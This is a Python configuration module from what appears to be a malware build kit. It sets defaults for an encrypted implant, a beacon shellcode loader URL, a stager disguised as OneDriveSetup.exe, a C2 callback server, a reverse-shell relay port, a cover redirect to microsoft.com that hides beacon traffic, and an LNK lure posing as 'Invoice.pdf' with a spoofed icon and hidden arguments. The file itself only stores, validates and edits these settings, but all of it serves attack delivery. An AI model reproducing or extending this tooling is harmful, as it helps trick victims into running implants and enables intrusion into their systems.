# bab/config.py — paths, default config, persistence, validators, display/edit

import json
import tempfile
from pathlib import Path

from .ui import section, ok, err, info, prompt, cyan, grey

# ── Paths ─────────────────────────────────────────────────────────────────────────
HERE        = Path(__file__).parent.parent.resolve()
ROOT        = HERE.parent
CONFIG_FILE = HERE / "build_config.json"
BUILD_DIR   = Path(tempfile.gettempdir()) / "rizzbuild"
IMPLANT_OUT = ROOT / "backdoors" / "implant"

DEFAULT_CONFIG = {
    # Implant crypto
    "key":             "changeme32byteskeypadding_here!",
    "iv":              "changeme16byteiv",
    "imp_id":          "TargetOp2025",
    # Station — all URLs derive from this base
    "station":         "http://127.0.0.1",
    "url":             "http://127.0.0.1",
    "loader_url":      "http://127.0.0.1/backdoors/implant/beacon.bin",
    "stager_url":      "http://127.0.0.1/backdoors/stagers/OneDriveSetup.exe",
    # C2 server — what the station calls back to (ThornC2). Separate from station URL.
    "c2_url":          "http://127.0.0.1",
    # Relay port on the station for TCP reverse shells
    "relay_port":      4444,
    # Cover redirect — non-beacon traffic gets 301'd here
    "cover_redirect":  "https://www.microsoft.com",
    # Stager
    "stager_name":     "invoice",
    "stager_output":   "backdoors/stagers",
    # LNK
    "lnk_name":        "Invoice.pdf",
    "lnk_fake_path":   r"C:\Users\Public\Documents\Invoice.pdf",
    "lnk_icon":        r"%WINDIR%\System32\shell32.dll",
    "lnk_icon_index":  45,
    "lnk_type":        "SPOOFEXE_HIDEARGS_DISABLETARGET",
    "lnk_output_dir":  "backdoors/stagers",
    "lnk_tool_path":   "/home/kali/tools/lnk-it-up",
    # ZIP embed
    "zip_stager_name": "OneDriveSetup.exe",
}

# ── Persistence ───────────────────────────────────────────────────────────────────
def load_config() -> dict:
    if CONFIG_FILE.exists():
        try:
            return json.loads(CONFIG_FILE.read_text())
        except Exception:
            pass
    return dict(DEFAULT_CONFIG)

def save_config(cfg: dict):
    CONFIG_FILE.write_text(json.dumps(cfg, indent=2))

def resolve_dir(path_str: str) -> Path:
    """Resolve an output directory path relative to ROOT if not absolute."""
    p = Path(path_str)
    return p if p.is_absolute() else ROOT / p

# ── Validators ───────────────────────────────────────────────────────────────────
def validate_key(v: str):
    if len(v) > 32:
        return f"Key too long ({len(v)} bytes, max 32)"
    if len(v) < 8:
        return "Key too short (min 8 bytes recommended)"
    return True

def validate_iv(v: str):
    if len(v) > 16:
        return f"IV too long ({len(v)} bytes, max 16)"
    if len(v) < 8:
        return "IV too short (min 8 bytes recommended)"
    return True

def validate_url(v: str):
    if len(v) >= 256:
        return f"URL too long ({len(v)} bytes, max 255)"
    if not v.startswith(("http://", "https://")):
        return "URL must start with http:// or https://"
    return True

def validate_imp_id(v: str):
    if len(v) >= 64:
        return f"Implant ID too long ({len(v)} bytes, max 63)"
    return True

# ── Display / edit ────────────────────────────────────────────────────────────────
def _station_base(cfg: dict) -> str:
    return cfg.get("station", cfg.get("url", "http://127.0.0.1")).rstrip("/")

def show_config(cfg: dict):
    section("Current Configuration")
    station = _station_base(cfg)
    fields = [
        ("Station",      station,                        "base URL for all payloads"),
        ("Key",          cfg["key"],                     f"{len(cfg['key'])} / 32 bytes"),
        ("IV",           cfg["iv"],                      f"{len(cfg['iv'])} / 16 bytes"),
        ("Implant ID",   cfg["imp_id"],                  ""),
        ("Implant URL",  cfg["url"],                     "implant beacons here (station)"),
        ("C2 URL",       cfg.get("c2_url", cfg["url"]), "station calls back here (ThornC2)"),
        ("Relay Port",   str(cfg.get("relay_port", 4444)), "TCP relay for reverse shells"),
        ("Cover Redirect", cfg.get("cover_redirect", "https://www.microsoft.com"), "non-beacon traffic redirect"),
        ("Loader URL",   cfg["loader_url"],              "shellcode the loader fetches"),
        ("Stager URL",   cfg["stager_url"],              "loader hosted on station"),
    ]
    for name, val, note in fields:
        note_str = f"  {grey(note)}" if note else ""
        print(f"    {cyan(name + ':'): <22} {val}{note_str}")

def edit_config(cfg: dict) -> dict:
    section("Edit Configuration")
    print(grey("  Press Enter to keep the current value.\n"))

    cur_station = _station_base(cfg)
    new_station = prompt("Station base URL        ", cur_station, validate_url)
    if new_station != cur_station:
        cfg["station"]    = new_station
        cfg["url"]        = new_station
        cfg["loader_url"] = new_station + "/backdoors/implant/beacon.bin"
        cfg["stager_url"] = new_station + "/backdoors/stagers/OneDriveSetup.exe"
        info(f"URLs updated to station: {new_station}")
    else:
        cfg["station"] = new_station

    cfg["key"]    = prompt("AES Key    (max 32 bytes)", cfg["key"],    validate_key)
    cfg["iv"]     = prompt("AES IV     (max 16 bytes)", cfg["iv"],     validate_iv)
    cfg["imp_id"] = prompt("Implant ID              ", cfg["imp_id"], validate_imp_id)

    print(grey("\n  Override individual URLs (or press Enter to keep):"))
    cfg["url"]        = prompt("Implant URL  (→ station) ", cfg["url"],                     validate_url)
    cfg["c2_url"]     = prompt("C2 URL       (→ ThornC2) ", cfg.get("c2_url", cfg["url"]), validate_url)
    relay_str = prompt("Relay port   (TCP shells) ", str(cfg.get("relay_port", 4444)), lambda v: True if v.isdigit() else "Port must be a number")
    cfg["relay_port"] = int(relay_str)
    cfg["cover_redirect"] = prompt("Cover redirect URL      ", cfg.get("cover_redirect", "https://www.microsoft.com"), validate_url)
    cfg["loader_url"] = prompt("Loader shellcode URL    ", cfg["loader_url"],               validate_url)
    cfg["stager_url"] = prompt("Stager download URL     ", cfg["stager_url"],               validate_url)

    save_config(cfg)
    ok("Configuration saved to build_config.json")
    return cfg
